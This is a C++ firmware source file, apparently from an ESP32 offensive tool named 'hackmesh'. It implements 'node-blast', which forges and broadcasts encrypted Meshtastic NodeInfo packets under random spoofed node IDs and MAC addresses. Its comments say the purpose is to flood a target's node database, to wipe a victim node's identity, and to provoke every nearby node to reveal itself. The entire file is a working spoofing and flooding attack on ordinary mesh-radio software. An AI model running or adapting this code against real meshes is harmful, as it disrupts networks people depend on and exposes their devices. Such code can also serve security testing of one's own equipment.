#include "node_blast.h"

#include <Arduino.h>
#include <esp_random.h>
#include <string.h>

#include <pb_decode.h>
#include <pb_encode.h>

#include "api.h"
#include "control.h"
#include "config.h"
#include "frame.h"
#include "hackmesh.pb.h"
#include "hm_log.h"
#include "meshcrypto.h"

namespace hm {

// Meshtastic PacketHeader — fixed 16-byte layout (little-endian on ESP32).
// A packed struct, not hand-indexed buffers: bounded and overflow-free.
struct __attribute__((packed)) MeshHeader {
  uint32_t to;
  uint32_t from;
  uint32_t id;
  uint8_t flags;
  uint8_t channel;
  uint8_t next_hop;
  uint8_t relay_node;
};
static_assert(sizeof(MeshHeader) == 16, "header must be 16 bytes");

static NodeBlast *s_inst = nullptr;  // singleton for nodeBlastRunning()

void NodeBlast::begin(PacketBus &bus, Api &api) {
  bus_ = &bus;
  s_inst = this;

  // Tool as a bus participant: receive CONTROL signals (e.g. END -> stop).
  bus.subscribe([this](const Frame &f) {
    if (f.kind == Frame::CONTROL && f.level == CTRL_END) {
      active_ = false;
      logf("node-blast: stopped by CONTROL/END");
    }
  });

  // The route just funnels the protobuf body to the loop task; applyCmd() runs
  // there (single-threaded with tick(), so no locking on tool state).
  api.post("/api/tools/node-blast", [](Req &req, Res &res) {
    controlPostBody(CMD_NODEBLAST, (const uint8_t *)req.body().c_str(), req.body().length());
    res.status(202, "queued");
  });
}

void NodeBlast::applyCmd(const uint8_t *data, size_t len) {
  static hackmesh_NodeBlast cmd;  // ~2.6 KB — off the loop-task stack (loop task is single-threaded)
  cmd = hackmesh_NodeBlast_init_zero;
  pb_istream_t is = pb_istream_from_buffer(data, len);
  if (!pb_decode(&is, hackmesh_NodeBlast_fields, &cmd)) {
    logf("node-blast: bad protobuf");
    return;
  }
  if (cmd.stop) {
    active_ = false;
    logf("node-blast: stop");
    return;
  }
  nameCount_ = cmd.names_count > MAX_NAMES ? MAX_NAMES : cmd.names_count;
  for (int i = 0; i < nameCount_; i++)
    strlcpy(names_[i], cmd.names[i], sizeof(names_[i]));
  if (nameCount_ == 0) {  // fall back to a single default name
    strlcpy(names_[0], "hackmesh", sizeof(names_[0]));
    nameCount_ = 1;
  }
  strlcpy(shortName_, cmd.short_name[0] ? cmd.short_name : "HAX", sizeof(shortName_));
  randomFrom_ = (cmd.from == 0);  // pinned 'from' => deterministic ids; else random per frame
  baseFrom_ = cmd.from;
  count_ = cmd.count;
  interval_ = cmd.interval_ms ? (int)cmd.interval_ms : 500;
  keyLen_ = cmd.key.size > sizeof(key_) ? sizeof(key_) : cmd.key.size;
  memcpy(key_, cmd.key.bytes, keyLen_);
  channel_ = cmd.channel ? (uint8_t)cmd.channel : 0x08;
  wantResponse_ = cmd.want_response;
  nameIdx_ = 0;
  active_ = true;
  last_ = 0;
  logf("node-blast: start base=0x%08x names=%d count=%d interval=%d wantResp=%d",
       baseFrom_, nameCount_, count_, interval_, wantResponse_);
}

void NodeBlast::tick() {
  if (!active_ || !bus_ || nameCount_ == 0) return;
  uint32_t now = millis();
  if (now - last_ < (uint32_t)interval_) return;
  last_ = now;
  // Pinned base 'from' => stable per-name ids (baseFrom_ + index); otherwise a
  // fresh random node id every frame, so the target's NodeDB fills with distinct
  // spoofed nodes rather than one id updated over and over.
  // high bit set so a random id is never 0 (node-num 0 is invalid -> dropped).
  uint32_t from = randomFrom_ ? (esp_random() | 0x80000000u) : (baseFrom_ + nameIdx_);
  blastOne(names_[nameIdx_], from);
  nameIdx_ = (nameIdx_ + 1) % nameCount_;
  if (count_ > 0 && --count_ == 0) active_ = false;
}

void NodeBlast::blastOne(const char *longName, uint32_t from) {
  // 1) craft User (nanopb, bounded). A random macaddr = the foreign-MAC lever
  // that proves spoofing (and, aimed at a victim id, drives the identity wipe).
  hackmesh_MeshUser user = hackmesh_MeshUser_init_zero;
  snprintf(user.id, sizeof(user.id), "!%08x", from);
  strlcpy(user.long_name, longName, sizeof(user.long_name));
  strlcpy(user.short_name, shortName_, sizeof(user.short_name));
  uint32_t r1 = esp_random(), r2 = esp_random();
  user.macaddr.size = 6;
  memcpy(user.macaddr.bytes, &r1, 4);
  memcpy(user.macaddr.bytes + 4, &r2, 2);
  user.hw_model = 43;  // HELTEC_V3 — must be a real model; UNSET(0) nodes are
                       // treated as incomplete placeholders and hidden from the list

  uint8_t userBuf[96];
  pb_ostream_t uos = pb_ostream_from_buffer(userBuf, sizeof(userBuf));
  if (!pb_encode(&uos, hackmesh_MeshUser_fields, &user)) return;

  // 2) wrap in Data{portnum=NODEINFO_APP, payload=User}.
  hackmesh_MeshData data = hackmesh_MeshData_init_zero;
  data.portnum = 4;  // NODEINFO_APP
  data.payload.size = uos.bytes_written;
  memcpy(data.payload.bytes, userBuf, uos.bytes_written);
  // want_response=true makes real nodes answer a NodeInfo with their OWN NodeInfo
  // (Meshtastic NodeInfoModule replies to a request) — turns the blast into an
  // active harvest that provokes the mesh to reveal every node in earshot.
  data.want_response = wantResponse_;

  uint8_t dataBuf[160];
  pb_ostream_t dos = pb_ostream_from_buffer(dataBuf, sizeof(dataBuf));
  if (!pb_encode(&dos, hackmesh_MeshData_fields, &data)) return;

  // 3) encrypt with the configured channel key.
  uint32_t pid = esp_random();
  uint8_t key[32];
  size_t klen = meshExpandKey(key_, keyLen_, key);
  if (!klen) {
    memcpy(key, meshDefaultKey(), 16);
    klen = 16;
  }
  uint8_t enc[160];
  meshCrypt(key, klen, pid, from, dataBuf, enc, dos.bytes_written);

  // 4) prepend the 16-byte header -> raw radio frame.
  MeshHeader h;
  h.to = 0xFFFFFFFFu;  // broadcast
  h.from = from;
  h.id = pid;
  h.flags = (config.hop & 0x07) | ((config.hop & 0x07) << 5);  // global hop limit
  h.channel = channel_;                      // configured channel hash
  h.next_hop = 0;
  h.relay_node = 0;

  uint8_t pkt[sizeof(MeshHeader) + 160];
  memcpy(pkt, &h, sizeof(h));
  memcpy(pkt + sizeof(h), enc, dos.bytes_written);

  Frame f;
  f.dir = Frame::TX;
  f.timestampMs = millis();
  f.payload = pkt;
  f.len = sizeof(h) + dos.bytes_written;
  bus_->publish(f);
}

bool nodeBlastRunning() { return s_inst && s_inst->running(); }

}  // namespace hm
